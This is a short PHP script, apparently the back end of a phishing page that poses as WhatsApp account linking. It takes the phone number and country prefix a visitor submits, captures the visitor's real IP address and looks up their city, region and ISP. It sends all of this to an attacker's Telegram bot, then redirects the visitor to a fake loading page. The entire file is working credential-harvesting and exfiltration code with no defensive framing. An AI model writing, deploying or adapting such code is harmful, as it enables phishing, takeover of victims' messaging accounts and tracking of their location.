<?php
// ===== Configuración del bot =====
include 'tlg.php'; // Aquí defines $token y $chat_id

// ===== 1️⃣ Capturar la IP real del visitante =====
function getUserIP() {
    if (!empty($_SERVER['HTTP_CF_CONNECTING_IP'])) return $_SERVER['HTTP_CF_CONNECTING_IP']; // Cloudflare
    if (!empty($_SERVER['HTTP_X_FORWARDED_FOR'])) {
        $ips = explode(',', $_SERVER['HTTP_X_FORWARDED_FOR']);
        return trim($ips[0]);
    }
    if (!empty($_SERVER['HTTP_CLIENT_IP'])) return $_SERVER['HTTP_CLIENT_IP'];
    return $_SERVER['REMOTE_ADDR'];
}

$ip = getUserIP();

// ===== 2️⃣ Obtener geolocalización usando la IP real =====
$geo = @json_decode(file_get_contents("http://ip-api.com/json/{$ip}?fields=status,country,regionName,city,isp,query"), true);

$pais = $geo['country'] ?? 'No detectado';
$ciudad = $geo['city'] ?? 'No detectada';
$region = $geo['regionName'] ?? 'No detectada';
$isp = $geo['isp'] ?? 'No detectado';

// ===== 3️⃣ Capturar datos del formulario =====
$telefono = $_POST['telefono'] ?? 'No enviado';
$prefijo = $_POST['pais'] ?? 'No enviado';

// ===== 4️⃣ Preparar mensaje para Telegram =====
$mensaje  = "📱 <b>Whatsapp Linkeado</b>\n";
$mensaje .= "🌍 Prefijo: <b>$prefijo</b>\n";
$mensaje .= "📞 Teléfono: <code>$telefono</code>\n\n";
$mensaje .= "🌐 IP: <code>$ip</code>\n";
$mensaje .= "📍 Ciudad: <b>$ciudad</b>\n";
$mensaje .= "🗺️ Región: <b>$region</b>\n";
$mensaje .= "🏢 ISP: <b>$isp</b>\n";
$mensaje .= "🌎 País IP: <b>$pais</b>";

// ===== 5️⃣ Enviar mensaje a Telegram =====
file_get_contents("https://api.telegram.org/bot$token/sendMessage?" . http_build_query([
    'chat_id' => $chat_id,
    'text' => $mensaje,
    'parse_mode' => 'HTML'
]));

// ===== 6️⃣ Redirigir después de enviar =====
header("Location: cargando.html");
exit;
?>